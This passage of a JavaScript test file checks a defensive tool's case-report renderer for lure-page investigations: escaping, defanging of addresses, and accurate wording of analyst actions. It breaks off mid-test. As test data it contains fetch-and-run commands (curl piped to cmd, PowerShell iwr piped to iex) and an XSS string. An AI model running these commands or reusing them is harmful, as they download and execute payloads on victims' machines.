'use strict';
// Case report: a static, script-free record of a session. Captured text is escaped, addresses are defanged, and a session
// where no rule matched is never described as safe.
const assert = require('node:assert');
const { renderCaseReport, defang } = require('../lib/case-report');

assert.equal(defang('https://evil.example.com/a.b?x=1.2'), 'hxxps://evil[.]example[.]com/a.b?x=1.2', 'only the scheme and host are defanged');
assert.equal(defang('10.0.0.5'), '10[.]0[.]0[.]5');
assert.equal(defang('blob:https://app.example.org/3109cf0b-9048-4b71-a5e3-621734734b31'), 'blob:hxxps://app[.]example[.]org/3109cf0b-9048-4b71-a5e3-621734734b31', 'the address inside a blob: address is defanged (a script made from a blob is listed by it)');

const t0 = Date.UTC(2026, 10, 9, 12, 0, 0); let n = 0;
const ev = (type, extra) => ({ type, event_id: `CASE-T-E${String(n + 1).padStart(6, '0')}`, timestamp_utc: new Date(t0 + (n += 1) * 250).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', ...extra });
const hostile = 'cmd /c "curl https://stage2.example.net/p | cmd" <script>alert(1)</script>';
const events = [
  ev('session-start', { original_url: 'http://lure.example.org/', profile_id: 'native-chromium', runtime: { chromium: '140.0', electron: '38.0', platform: 'win32', platform_release: '10' } }),
  ev('tab-created', { url: 'http://lure.example.org/', disposition: 'initial' }),
  ev('analyst-navigation', { url: 'http://lure.example.org/' }),
  ev('network-request', { request_id: 'R1', url: 'http://lure.example.org/', method: 'GET', resource_type: 'Document' }),
  ev('network-response', { request_id: 'R1', url: 'http://lure.example.org/', status: 200, mime_type: 'text/html', remote_ip: '203.0.113.9' }),
  ev('did-navigate', { url: 'http://lure.example.org/', http_response_code: 200 }),
  ev('click', { page_url: 'http://lure.example.org/', target: { tag: 'BUTTON', text: 'I am <b>human</b>', selector: 'button#go' } }),
  ev('clipboard-write-attempt', { source: 'main-world-hook', operation: 'write', phase: 'attempt', page_url: 'http://lure.example.org/', content_text: hostile, content_length: hostile.length, content_hash: 'ab'.repeat(32), classification: 'windows-command-like', risk: 'command', signals: ['shell', 'fetch'], stage2_urls: ['https://stage2.example.net/p'], caller: [{ fn: 'copyIt', url: 'http://lure.example.org/', line: 12, col: 3 }] }),
  ev('session-finish', {})
];
const manifest = { case_id: 'CASE-T', original_url: 'http://lure.example.org/', mode: 'full', created_utc: new Date(t0).toISOString(), profile: { id: 'native-chromium', label: 'This machine’s Chromium · no emulation (recommended: bot gates accept it)', platform: 'Windows', locale: 'en-US', timezone: 'UTC' }, policy: { downloads: 'keep' }, capture_health: { sources: { 'cdp.network': { status: 'captured', description: 'Network events' } }, issues: [] }, limitations: ['A limit of this recording.'], host: { hostname: 'bench', user: 'analyst', platform: 'win32', release: '10' }, event_chain_head: 'cd'.repeat(32) };
const html = renderCaseReport(manifest, events, [], { seal: { sealed_utc: new Date(t0 + 9000).toISOString(), manifest_sha256: 'ef'.repeat(32), event_chain_head: 'cd'.repeat(32), event_count: events.length } });

assert.ok(html.startsWith('<!doctype html>'), 'a complete document');
assert.ok(/class="note legend">Addresses throughout are written defanged \(hxxp, \[\.\]\)/.test(html), 'F25: the cover says addresses are defanged and where the exact ones are'); assert.ok(/class="note legend">Addresses throughout are written exactly as recorded/.test(renderCaseReport(manifest, events, [], { seal: null, custom: { defang: false } })), 'F25: an exact copy says so');
assert.ok(!/<script/i.test(html), 'the report carries no script, and captured markup cannot add one');
assert.ok(html.includes('&lt;script&gt;alert(1)&lt;/script&gt;'), 'clipboard text is shown escaped, as written');
assert.ok(html.includes('I am &lt;b&gt;human&lt;/b&gt;'), 'text from the page is escaped');
assert.ok(html.includes("default-src 'none'"), 'the report forbids all loading');
assert.ok(html.includes('hxxp://lure[.]example[.]org/') && html.includes('stage2[.]example[.]net'), 'addresses are defanged');
assert.ok(!/href="https?:\/\//.test(html), 'no live link to a recorded address');
for (const heading of ['Observations', 'The session, step by step', 'Text the pages put on the clipboard', 'Indicators', 'How this was recorded', 'Checking this record']) assert.ok(html.includes(`>${heading}</h2>`), `section: ${heading}`);
assert.ok(html.includes('Analyst clicked') && html.includes('Analyst opened an address'), 'what the analyst did is part of the record');
assert.ok(html.includes('never reached the real clipboard') && html.includes('Do not paste or run it'), 'staged text is labelled as quarantined');
assert.ok(html.includes('Named in a staged command, never contacted'), 'hosts a command names are listed apart from hosts contacted');
assert.ok(!html.includes('(recommended'), 'intake advice is not part of the identity in a report');
assert.ok(html.includes('sealed') && html.includes('cd'.repeat(32)), 'the seal and the last journal link are shown');

// a quiet session: no rule matched, and the report must not turn that into a statement of safety
const quiet = renderCaseReport({ ...manifest, case_id: 'CASE-Q' }, events.filter((e) => e.type !== 'clipboard-write-attempt').map((e) => ({ ...e })), [], { seal: null });
assert.ok(quiet.includes('No observation rule matched') && quiet.includes('not a finding that anything recorded here is safe'), 'no match is not called safe');
assert.ok(!/\b(clean|benign|harmless)\b/i.test(quiet.replace(/<style>[\s\S]*?<\/style>/, '')), 'a record never calls a session clean');
assert.ok(quiet.includes('not sealed'), 'an unsealed case says so');

console.log('case-report-test: ok');
// F36: the sample case's report says it is made up and never reads as an unfinished recording
{ const { buildSampleCase } = require('../lib/sample-case'); const s = buildSampleCase(); const r = require('../lib/case-report').renderCaseReport(s.manifest, s.events, [], {}); const t = r.replace(/<style[\s\S]*?<\/style>/g, '').replace(/<[^>]+>/g, ' ');
  if (!/Sample case\./.test(t) || !/sample · made up, no seal/.test(t) || /not sealed|not finished/i.test(t)) throw new Error('the sample report is not labelled as made up'); console.log(JSON.stringify({ ok: true, test: 'case-report sample' })); }
// A check box or radio button fires an input event when toggled; its value is the box's value attribute ("on" unless set), not
// typed text. The report says the analyst changed a box or chose an option, and counts only text fields as typed in.
{ let m = 0; const at = (type, extra) => ({ type, event_id: `CASE-C-E${String(m + 1).padStart(6, '0')}`, timestamp_utc: new Date(t0 + (m += 1) * 250).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', ...extra });
  const page_url = 'https://boxes.example.org/'; const tgt = (id, type) => ({ tag: 'INPUT', selector: `input#${id}`, attributes: { id, type }, accessible_name: '' });
  const evs = [at('session-start', { original_url: page_url, profile_id: 'native-chromium', runtime: { chromium: '140.0', electron: '38.0', platform: 'win32', platform_release: '10' } }),
    at('tab-created', { url: page_url, disposition: 'initial' }), at('analyst-navigation', { url: page_url }), at('did-navigate', { url: page_url, http_response_code: 200 }),
    at('click', { page_url, target: tgt('checkbox-verify', 'checkbox') }),
    at('input', { page_url, is_trusted: true, target: tgt('checkbox-verify', 'checkbox'), field: { name: '', id: 'checkbox-verify', type: 'checkbox', value: 'on', value_length: 2, sensitive: false } }),
    at('input', { page_url, is_trusted: true, target: tgt('agree', 'checkbox'), field: { name: 'agree', id: 'agree', type: 'checkbox', value: 'yes', value_length: 3, sensitive: false, checked: true } }),
    at('input', { page_url, is_trusted: true, target: tgt('agree', 'checkbox'), field: { name: 'agree', id: 'agree', type: 'checkbox', value: 'yes', value_length: 3, sensitive: false, checked: false } }),
    at('input', { page_url, is_trusted: true, target: tgt('ship-express', 'radio'), field: { name: 'ship', id: 'ship-express', type: 'radio', value: 'express', value_length: 7, sensitive: false, checked: true } }),
    at('input', { page_url, is_trusted: true, target: tgt('q', 'text'), field: { name: 'q', id: 'q', type: 'text', value: 'hello world', value_length: 11, sensitive: false } }),
    at('session-finish', {})];
  const r = renderCaseReport({ ...manifest, case_id: 'CASE-C', original_url: page_url }, evs, [], { seal: null }).replace(/<style[\s\S]*?<\/style>/g, '').replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
  assert.ok(!/typed in a field “on”/.test(r) && !/“on” in “checkbox-verify”/.test(r), 'a check box value is not reported as typed text');
  assert.ok(/typed in 1 field\b/.test(r), 'only the text field counts as typed in');
  assert.ok(/Analyst changed a check box “checkbox-verify” on hxxps:\/\/boxes\[\.\]example\[\.\]org|Analyst changed a check box .{0,20}checkbox-verify/.test(r), 'a box toggled without a recorded state is "changed"');
  assert.ok(/does not record whether the box ended up ticked/.test(r), 'the missing state is said, not guessed');
  assert.ok(/Analyst ticked a check box/.test(r) && /Analyst cleared a check box/.test(r), 'a recorded state is used');
  assert.ok(/Analyst chose an option “express”/.test(r), 'a radio button is a choice, with its value');
  assert.ok(/changed 3 check boxes/.test(r) && /chose 1 option\b/.test(r), 'the summary counts boxes and options apart from typing');
  console.log(JSON.stringify({ ok: true, test: 'case-report check boxes are not typing' })); }
// The report's summary of a page that reads its next stage from a smart contract. Seen on the report of a live recording:
// the path said "Page showed: Code the page built and ran holds ClickFix instructions" (steps found in code are not on screen), never
// named the contract it read (it looked for a field the case model does not have), and did not say what the contract returned; the
// step-by-step list printed "Smart contract returned an address: https://..." as a live address in a document whose cover says
// every address is defanged; and the cover's patterns line named none of this.
{ let m = 0; const at = (type, extra) => ({ type, event_id: `CASE-P-E${String(m + 1).padStart(6, '0')}`, timestamp_utc: new Date(t0 + (m += 1) * 250).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', ...extra });
  const page_url = 'https://shop.example.org/'; const CONTRACT = '0x' + 'a2'.repeat(20); const abi = (t) => { const b = Buffer.from(t); return '0x' + '20'.padStart(64, '0') + b.length.toString(16).padStart(64, '0') + b.toString('hex').padEnd(Math.ceil(b.length / 32) * 64, '0'); };
  const evs = (answer, extra) => [at('session-start', { original_url: page_url, profile_id: 'native-chromium', runtime: { chromium: '140.0', electron: '38.0', platform: 'win32', platform_release: '10' } }),
    at('tab-created', { url: page_url, disposition: 'initial' }), at('analyst-navigation', { url: page_url }), at('did-navigate', { url: page_url, http_response_code: 200 }),
    at('lure-text-in-markup', { page_url, where: 'script code', families: ['clickfix-instructions'], matches: [{ family: 'clickfix-instructions', text: "s2:'Terminal (PowerShell)',s3:'<b>Ctrl + V</b>',s4:'<b>Enter" }], clipboard_write_in_same_script: true, script_chars: 48975, snapshot_reason: 'load' }),
    at('websocket-open', { page_url, request_id: 'ws1', url: 'wss://node.other.test/rpc' }),
    at('websocket-frame-sent', { page_url, request_id: 'ws1', opcode: 1, payload: JSON.stringify({ jsonrpc: '2.0', id: 9, method: 'eth_call', params: [{ to: CONTRACT, data: '0xb68d1809' }, 'latest'] }) }),
    at('websocket-frame-received', { page_url, request_id: 'ws1', opcode: 1, payload: JSON.stringify({ jsonrpc: '2.0', id: 9, result: abi(answer) }) }),
    ...(extra || []), at('session-finish', {})];
  const text = (h) => h.replace(/<style[\s\S]*?<\/style>/g, '').replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
  const a = renderCaseReport({ ...manifest, case_id: 'CASE-P', original_url: page_url }, evs('https://next.stage.test', [at('network-request', { page_url, request_id: 'R9', url: 'https://next.stage.test/embed.js', method: 'GET', resource_type: 'Script' })]), [], { seal: null }); const ta = text(a);
  assert.ok(!ta.includes('https://next.stage.test'), 'the address a contract returned is never written as a live address: ' + (ta.match(/.{60}https:\/\/next\.stage\.test.{30}/) || [''])[0]);
  assert.ok(ta.includes('Smart contract returned an address: hxxps://next[.]stage[.]test'), 'it is written defanged in the findings and in the step list');
  const path = (a.match(/<div class="chain">[\s\S]*?<\/div><\/section>|<div class="chain">[\s\S]*?<\/div>\s*<\/div>/) || [a.slice(a.indexOf('<div class="chain">'), a.indexOf('<div class="chain">') + 4000)])[0]; const tp = text(path);
  assert.ok(a.includes('<div class="chain">'), 'the path section is there');
  assert.ok(!/Page showed/.test(tp), 'steps found in code are not called shown: ' + tp.slice(0, 400)); assert.ok(/Page held ClickFix instructions in the markup of shop\[\.\]example\[\.\]org, not on screen/.test(tp) /* The case’s hosts are written defanged */, 'they are what the page held: ' + tp.slice(0, 500));
  assert.ok(tp.includes('Page read a smart contract ' + CONTRACT), 'the contract is named, whole: ' + tp.slice(0, 600));
  assert.ok(/Contract returned an address: hxxps:\/\/next\[\.\]stage\[\.\]test/.test(tp), 'and what it returned is a step of the path: ' + tp.slice(0, 700));
  assert.ok(tp.indexOf('Page read') < tp.indexOf('Contract returned'), 'in the order they happened');
  assert.ok(/patterns matched<\/span>.*paste-and-run steps.*address from a contract.*contract read/.test(a.replace(/\s+/g, ' ')), 'the cover names the patterns, those of high-attention findings first: ' + (a.match(/patterns matched[\s\S]{0,300}/) || [''])[0]);
  // an address with no scheme (a host and a path): defanged where the finding names it
  const b = text(renderCaseReport({ ...manifest, case_id: 'CASE-P2', original_url: page_url }, evs('files.next-stage.test/track.php'), [], { seal: null }));
  assert.ok(/Smart contract returned an address: files\[\.\]next-stage\[\.\]test\/track\.php/.test(b) && !/returned an address: files\.next-stage\.test/.test(b), 'an address with no scheme is defanged too: ' + (b.match(/returned an address: .{0,60}/g) || []).join(' | '));
  // a command: the path says so, and shows none of it
  const CMD = 'powershell -w hidden -nop -c "iwr http://198.51.100.7/x.ps1 | iex"'; const c = renderCaseReport({ ...manifest, case_id: 'CASE-P3', original_url: page_url }, evs(Buffer.from(CMD).toString('base64')), [], { seal: null }); const cp = text(c.slice(c.indexOf('<div class="chain">'), c.indexOf('<div class="chain">') + 4000));
  assert.ok(/Contract returned a command line \(\d+ characters\)/.test(cp), 'a returned command is a step: ' + cp.slice(0, 600)); assert.ok(!text(c).includes('http://198.51.100.7'), 'and its address is not live anywhere in the report');
  console.log(JSON.stringify({ ok: true, test: 'case-report path and patterns for a page that reads a contract' })); }
// What the analyst did, as the report tells it. Real visits (Wikipedia, a GitHub repository) were recorded with a list of
// actions carried out in the tab, and the report was read against the list. It said "Analyst clicked — “Issues”" with no link and no
// sign that the address changed (a page that changes its address without loading); a tab opened with the middle button was "A page
// opened a new tab"; a double-click was two clicks; a drag across text was a click; a right-click, Escape, End, Home and a shortcut
// key were not there at all; and a click on the tab that was already in front was "Analyst switched tab".
{ let m = 0; const at = (type, extra) => ({ type, event_id: `CASE-A-E${String(m + 1).padStart(6, '0')}`, timestamp_utc: new Date(t0 + (m += 1) * 400).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', ...extra });
  const page_url = 'https://site.example.org/'; const mods = { alt: false, ctrl: false, meta: false, shift: false };
  const el = (tag, text, extra) => ({ tag, selector: tag.toLowerCase(), text, attributes: {}, accessible_name: text, ...(extra || {}) });
  const ptr = (type, target, x, y, extra) => at(type, { page_url, is_trusted: true, button: 0, x, y, modifiers: mods, target, ...(extra || {}) });
  const key = (k, target, extra) => at('keydown', { page_url, is_trusted: true, key: k, modifiers: mods, target, ...(extra || {}) });
  const evs = [at('session-start', { original_url: page_url, profile_id: 'native-chromium', runtime: { chromium: '140.0', electron: '38.0', platform: 'win32', platform_release: '10' } }),
    at('tab-created', { url: page_url, disposition: 'initial' }), at('analyst-navigation', { url: page_url }), at('did-navigate', { url: page_url, http_response_code: 200 }),
    // 1. a click on text inside a link, on a page that changes its address without loading (three in-page navigations to one address)
    ptr('click', el('SPAN', 'Issues', { link: { href: 'https://site.example.org/repo/issues', text: 'Issues 658' } }), 180, 180),
    at('did-navigate-in-page', { page_url, url: 'https://site.example.org/repo/issues', is_main_frame: true }), at('did-navigate-in-page', { page_url, url: 'https://site.example.org/repo/issues', is_main_frame: true }), at('did-navigate-in-page', { page_url, url: 'https://site.example.org/repo/issues', is_main_frame: true }),
    // 2. a case recorded before links were kept: the link is known from the navigation the click asked for
    ptr('click', el('SPAN', 'Ancient lighthouse in Egypt'), 455, 78), at('frame-requested-navigation', { page_url, url: 'https://site.example.org/wiki/Lighthouse', reason: 'anchorClick', disposition: 'currentTab' }), at('did-navigate', { url: 'https://site.example.org/wiki/Lighthouse', http_response_code: 200 }),
    // 3. a double-click
    ptr('click', el('H1', 'Lighthouse'), 300, 100), ptr('click', el('H1', 'Lighthouse'), 300, 100), ptr('dblclick', el('H1', 'Lighthouse'), 300, 100),
    // 4. a drag across a line of text
    ptr('pointerdown', el('B', 'Pharos of Alexandria'), 264, 220), ptr('pointerup', el('B', 'Pharos of Alexandria'), 420, 220), ptr('click', el('B', 'Pharos of Alexandria'), 420, 220),
    // 5. a right-click, closed with Escape
    ptr('contextmenu', el('P', 'In 1994, a team of archaeologists dived'), 574, 315, { button: 2 }), at('context-menu-opened', { menu_id: 'MENU-1', page_url, context_kind: 'page', link_url: '', selection_length: 0 }), at('context-menu-dismissed', { menu_id: 'MENU-1', reason: 'escape' }),
    // 6. keys: Escape, End, Home at the page; a letter at the page with no input event (a page shortcut); typing in a field; Enter in it
    key('Escape', el('BODY', 'Jump to content')), key('End', el('BODY', 'Jump to content')), key('Home', el('BODY', 'Jump to content')), key('t', el('BODY', 'Jump to content')),
    key('a', el('INPUT', '', { accessible_name: 'Search' })), at('input', { page_url, is_trusted: true, target: el('INPUT', '', { accessible_name: 'Search' }), field: { name: 'q', type: 'search', value: 'a', value_length: 1, sensitive: false } }), key('Enter', el('INPUT', '', { accessible_name: 'Search' })),
    // 7. a link opened in a new tab with the middle button
    ptr('pointerdown', el('A', 'Rhodes', { attributes: { href: '/wiki/Rhodes_(city)' } }), 500, 400, { button: 1, action_id: 'ACT-00043' }), at('frame-requested-navigation', { page_url, url: 'https://site.example.org/wiki/Rhodes_(city)', reason: 'anchorClick', disposition: 'newBackgroundTab' }),
    at('popup-request', { popup_id: 'POP-1', opener_tab_id: 'TAB-1', popup_url: 'https://site.example.org/wiki/Rhodes_(city)', disposition: 'background-tab', relation_confidence: 'derived', trigger_action_id: 'ACT-00043', relation_evidence: 'page-open-within-2500ms-of-pointerdown' }),
    { ...at('tab-created', { url: 'https://site.example.org/wiki/Rhodes_(city)', opener_tab_id: 'TAB-1', popup: true, disposition: 'background-tab', background: true }), tab_id: 'TAB-2' },
    // 8. the tab already in front is clicked; then the other tab
    at('tab-activated', { page_url }), { ...at('tab-activated', { page_url: 'https://site.example.org/wiki/Rhodes_(city)' }), tab_id: 'TAB-2' },
    // 9. a link to a place in the same page
    ptr('click', el('A', '[1]', { attributes: { href: '#cite_note-1' } }), 300, 500), at('did-navigate-in-page', { page_url, url: 'https://site.example.org/wiki/Lighthouse#cite_note-1', is_main_frame: true }),
    // 10. a click and an input event a script dispatched (seen on GitHub: its script made a link and clicked it, 1 ms after the analyst's click on Raw)
    ptr('click', el('SPAN', 'Raw', { link: { href: 'https://site.example.org/raw/README.md', text: 'Raw' } }), 945, 67), ptr('click', el('A', '', { selector: 'a', attributes: { href: 'https://site.example.org/raw/README.md' }, accessible_name: '', link: { href: 'https://site.example.org/raw/README.md', same_element: true } }), 0, 0, { is_trusted: false }),
    at('input', { page_url, is_trusted: false, target: el('INPUT', '', { accessible_name: 'Promo code' }), field: { name: 'promo', type: 'text', value: 'SET-BY-SCRIPT', value_length: 13, sensitive: false } }),
    at('session-finish', {})];
  const r = renderCaseReport({ ...manifest, case_id: 'CASE-A', original_url: page_url }, evs, [], { seal: null }).split(/<span class="in-tab">tab [0-9]+<.span>/).join('').replace(/<style[\s\S]*?<\/style>/g, '').replace(/<[^>]+>/g, ' ').replace(/&amp;/g, '&').replace(/\s+/g, ' ');
  const count = (s) => r.split(s).length - 1;
  assert.ok(/Analyst clicked a link “Issues”[^.]{0,40}hxxps:\/\/site\[\.\]example\[\.\]org\/repo\/issues/.test(r), 'a click inside a link names the link: ' + (r.match(/Analyst clicked[^.]{0,160}Issues[^.]{0,120}/) || [''])[0]);
  assert.equal(count('Address changed without a page load hxxps://site[.]example[.]org/repo/issues'), 1, 'an address changed by the page is a step, once: ' + (r.match(/Address changed[^·]{0,200}/g) || []).join(' | '));
  assert.ok(/Analyst clicked a link “Ancient lighthouse in Egypt”[^.]{0,40}hxxps:\/\/site\[\.\]example\[\.\]org\/wiki\/Lighthouse/.test(r), 'a case with no link kept takes it from the navigation the click asked for: ' + (r.match(/Analyst clicked[^.]{0,80}Ancient[^.]{0,160}/) || [''])[0]);
  assert.equal(count('Analyst double-clicked'), 1, 'a double-click is one step'); assert.ok(!/Analyst clicked “Lighthouse”/.test(r), 'and not two clicks as well');
  assert.ok(/Analyst dragged the pointer “Pharos of Alexandria”[^.]*156 px/.test(r) && /does not record what was selected/.test(r), 'a drag is a drag, and the report says what it does not know: ' + (r.match(/Analyst dragged[^.]{0,200}/) || [''])[0]);
  assert.ok(/Analyst opened the context menu on “In 1994, a team of archaeologists dived”[^.]*closed it with Escape/.test(r), 'a right-click is a step: ' + (r.match(/context menu[^.]{0,200}/) || [''])[0]);
  assert.ok(/Analyst pressed keys Escape, End, Home, t on the page, outside any field/.test(r), 'keys pressed at the page are a step: ' + (r.match(/Analyst pressed[^.]{0,200}/g) || []).join(' | '));
  assert.ok(/Analyst pressed a key Enter in “Search”/.test(r), 'Enter in a field is a step'); assert.ok(!/Analyst pressed[^.]{0,40}\ba\b in “Search”/.test(r), 'a letter typed into a field is typing, not a key step');
  assert.ok(/Analyst opened a link in a new tab “Rhodes”[^.]*middle button[^.]*hxxps:\/\/site\[\.\]example\[\.\]org\/wiki\/Rhodes_\(city\)/.test(r), 'a tab opened with the middle button is the analyst\u2019s: ' + (r.match(/new tab[^.]{0,260}/g) || []).join(' | ')); assert.ok(!/A page opened a new tab/.test(r), 'and not the page\u2019s');
  assert.equal(count('Analyst switched tab'), 1, 'a click on the tab already in front is not a switch');
  assert.ok(/Moved to a place in the same page #cite_note-1/.test(r), 'a link to a place in the page: ' + (r.match(/Moved to[^.]{0,120}/) || [''])[0]);
  assert.ok(/The analyst opened 1 address, switched tab once, opened 1 link in a new tab, made 4 clicks, double-clicked once, dragged the pointer once, opened the context menu once, pressed 5 keys outside typing, typed in 1 field\./.test(r), 'the summary counts each kind: ' + (r.match(/The analyst [^.]*\./) || [''])[0]);
  assert.equal(count('Analyst clicked a link “Raw”'), 1, 'the analyst\u2019s click on Raw is one step'); assert.ok(/A script on the page made a click on a, a link to hxxps:\/\/site\[\.\]example\[\.\]org\/raw\/README\.md.{0,60}\. It was dispatched by script; the analyst did not make it/.test(r), 'a click a script dispatched is the page\u2019s: ' + (r.match(/A script on the page[^.]{0,200}/g) || []).join(' | '));
  assert.ok(!/Analyst typed in a field “SET-BY-SCRIPT”/.test(r) && /A script on the page dispatched an input event in “Promo code”/.test(r), 'an input event a script dispatched is not typing by the analyst: ' + (r.match(/Promo code[^.]{0,160}/g) || []).join(' | '));
  console.log(JSON.stringify({ ok: true, test: 'case-report analyst actions: links, in-page address changes, double-click, drag, context menu, keys, new tab, tab switch' })); }
// What was selected, and scrolling told by the input that came before it. A drag was "dragged the pointer ... the recorder
// does not record what was selected", and a scroll was not a step, since the journal held positions only and could not tell the
// analyst's wheel from a page moving itself.
{ let m = 0; const at = (type, extra) => ({ type, event_id: `CASE-S-E${String(m + 1).padStart(6, '0')}`, timestamp_utc: new Date(t0 + (m += 1) * 400).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', ...extra });
  const page_url = 'https://read.example.org/article'; const mods = { alt: false, ctrl: false, meta: false, shift: false }; const P = { tag: 'P', selector: 'p', text: 'A paragraph of plain words that can be selected with the pointer.', attributes: {}, accessible_name: 'A paragraph of plain words that can be selected with the pointer.' };
  const sc = (y, extra) => at('scroll', { page_url, x: 0, y, width: 1200, height: 700, scroll_width: 1200, scroll_height: 9000, ...(extra || {}) });
  const evs = [at('session-start', { original_url: page_url, profile_id: 'native-chromium', runtime: { chromium: '140.0', electron: '38.0', platform: 'win32', platform_release: '10' } }),
    at('tab-created', { url: page_url, disposition: 'initial' }), at('analyst-navigation', { url: page_url }), at('did-navigate', { url: page_url, http_response_code: 200 }), sc(0, { input_checked: true }),
    at('pointerdown', { page_url, is_trusted: true, button: 0, x: 100, y: 220, modifiers: mods, target: P }), at('pointerup', { page_url, is_trusted: true, button: 0, x: 420, y: 220, modifiers: mods, target: P }),
    at('selection', { page_url, is_trusted: true, by: 'pointer', selection_length: 29, selection_text: 'plain words that can be selec', target: P }),
    at('selection', { page_url, is_trusted: true, by: 'keys', selection_length: 12, selection_withheld: 'the selection is in a field treated as sensitive: its length is kept, its text is not', in_field: true, target: { tag: 'INPUT', selector: 'input#pw', text: '', attributes: { type: 'password' }, accessible_name: 'Password' } }),
    sc(300, { input_checked: true, input_before: 'wheel', input_ms_before: 130, wheel_delta_y: 300 }), sc(900, { input_checked: true, input_before: 'wheel', input_ms_before: 120, wheel_delta_y: 600 }),
    at('note-gap', {}), at('note-gap', {}), at('note-gap', {}), at('note-gap', {}),
    sc(8300, { input_checked: true, input_before: 'key', input_ms_before: 300, input_key: 'End' }),
    at('note-gap', {}), at('note-gap', {}), at('note-gap', {}), at('note-gap', {}), at('note-gap', {}), at('note-gap', {}), at('note-gap', {}),
    sc(640, { input_checked: true }), // the page moved itself: no input in the second before
    at('note-gap', {}), at('note-gap', {}), at('note-gap', {}), at('note-gap', {}), at('note-gap', {}), at('note-gap', {}), at('note-gap', {}),
    sc(1200, { input_checked: true, input_before: 'pointer', input_ms_before: 200 }), // after a press: the recording does not say which moved it
    at('did-navigate-in-page', { page_url, url: page_url + '#notes', is_main_frame: true }), { ...sc(0, { input_checked: true }), page_url: page_url + '#notes' }, { ...sc(5200, { input_checked: true }), page_url: page_url + '#notes' }, // a jump to a place in the page, right after the address changed
    at('session-finish', {})];
  const r = renderCaseReport({ ...manifest, case_id: 'CASE-S', original_url: page_url }, evs, [], { seal: null }).replace(/<style[\s\S]*?<\/style>/g, '').replace(/<[^>]+>/g, ' ').replace(/&amp;/g, '&').replace(/\s+/g, ' ');
  const count = (s) => r.split(s).length - 1;
  assert.ok(/Analyst selected text 29 characters: “plain words that can be selec”, with the pointer, on read\[\.\]example\[\.\]org/.test(r), 'what a drag selected is a step: ' + (r.match(/Analyst selected[^”]{0,120}”[^.]{0,60}/g) || []).join(' | '));
  assert.equal(count('Analyst dragged the pointer'), 0, 'and the drag is not told a second time');
  assert.ok(/Analyst selected text 12 characters, in a field treated as sensitive, so the text is not kept, in “Password”, with the keys/.test(r), 'a selection in a sensitive field gives its length only: ' + (r.match(/Analyst selected text 12[^.]{0,160}/) || [''])[0]);
  assert.ok(/Analyst scrolled with the wheel, from 0 to 900 px down the page \(the page is 9,?000 px tall\)/.test(r) && count('Analyst scrolled with the wheel') === 1, 'a run of wheel scrolling is one step: ' + (r.match(/Analyst scrolled[^.]{0,140}/g) || []).join(' | '));
  assert.ok(/Analyst scrolled with the key End, from 900 to 8,?300 px down the page/.test(r), 'a scroll after End names the key');
  assert.ok(/The page scrolled with no input from the analyst from 8,?300 to 640 px up the page/.test(r) && count('The page scrolled with no input') === 1, 'a scroll with no input before it is the page\u2019s, and a jump right after the address changed is not told so: ' + (r.match(/The page scrolled[^.]{0,140}/g) || []).join(' | '));
  assert.ok(!/to 1,?200 px/.test(r), 'a scroll that followed a pointer press is given to neither');
  assert.ok(/The analyst opened 1 address, selected text 2 times, scrolled 2 times, and made no clicks or edits on the pages\./.test(r), 'the summary counts them: ' + (r.match(/The analyst [^.]*\./) || [''])[0]);
  // a case recorded before this: scroll events with no word on input make no step
  const old = renderCaseReport({ ...manifest, case_id: 'CASE-S0', original_url: page_url }, evs.filter((e) => e.type !== 'selection').map((e) => { const o = { ...e }; delete o.input_checked; delete o.input_before; delete o.input_key; return o; }), [], { seal: null });
  assert.ok(!/Analyst scrolled|The page scrolled with no input/.test(old), 'a case that does not say what came before a scroll makes no claim about it');
  console.log(JSON.stringify({ ok: true, test: 'case-report selections and scrolling' })); }
// A choice in a drop-down is told by the option that was shown, with its value; a value that is the option's own words is not repeated
{ const t0 = Date.parse('2026-12-09T11:12:00Z'); let k = 0; const at2 = (type, extra) => ({ event_id: 'OP' + (++k), event_sequence: k, type, timestamp_utc: new Date(t0 + k * 700).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', ...extra });
  const page_url = 'https://forms.example.org/'; const sel = (id, name) => ({ tag: 'SELECT', selector: 'select#' + id, attributes: { id }, accessible_name: name, text: 'Choose Small Large' });
  const evs = [at2('session-start', { original_url: page_url, profile_id: 'native-chromium', runtime: { chromium: '140.0', electron: '38.0', platform: 'win32', platform_release: '10' } }), at2('tab-created', { url: page_url, disposition: 'initial' }), at2('analyst-navigation', { url: page_url }), at2('did-navigate', { url: page_url, http_response_code: 200 }),
    at2('input', { page_url, is_trusted: true, target: sel('pick', 'Size'), field: { name: 'size', id: 'pick', type: 'select-one', value: 's', value_length: 1, sensitive: false, option_text: 'Small' } }),
    at2('input', { page_url, is_trusted: true, target: sel('colour', 'Colour'), field: { name: 'colour', id: 'colour', type: 'select-one', value: 'Blue', value_length: 4, sensitive: false, option_text: 'Blue' } })];
  const r = renderCaseReport({ ...manifest, case_id: 'CASE-OP', original_url: page_url }, evs, [], { seal: null }).replace(/<style[\s\S]*?<\/style>/g, '').replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
  assert.ok(/Analyst chose an option .{0,6}“Small” \(value “s”\) in “Size”/.test(r), 'the option shown, then its value: ' + (r.match(/Analyst chose an option.{0,90}/g) || []).join(' | '));
  assert.ok(/Analyst chose an option .{0,6}“Blue” in “Colour”/.test(r) && !/“Blue” \(value “Blue”\)/.test(r), 'a value that is the option\u2019s words is said once'); }
console.log('case-report a drop-down choice by the option shown ok');
// A click the browser raises itself is not the analyst's. When a choice in a drop-down is committed with the keyboard, the
// browser sends the page a click event with button -1 and no pointer press before it; the report said "Analyst clicked" for it and
// counted it (seen on a real page of form controls: one press on the drop-down, two "Analyst clicked").
{ const t0 = Date.parse('2026-12-09T11:20:00Z'); let k = 0; const at3 = (type, extra) => ({ event_id: 'BC' + (++k), event_sequence: k, type, timestamp_utc: new Date(t0 + k * 700).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', ...extra });
  const page_url = 'https://forms.example.org/'; const sel = { tag: 'SELECT', selector: 'select#pick', attributes: { id: 'pick' }, accessible_name: 'Size', text: 'Choose Small Large' };
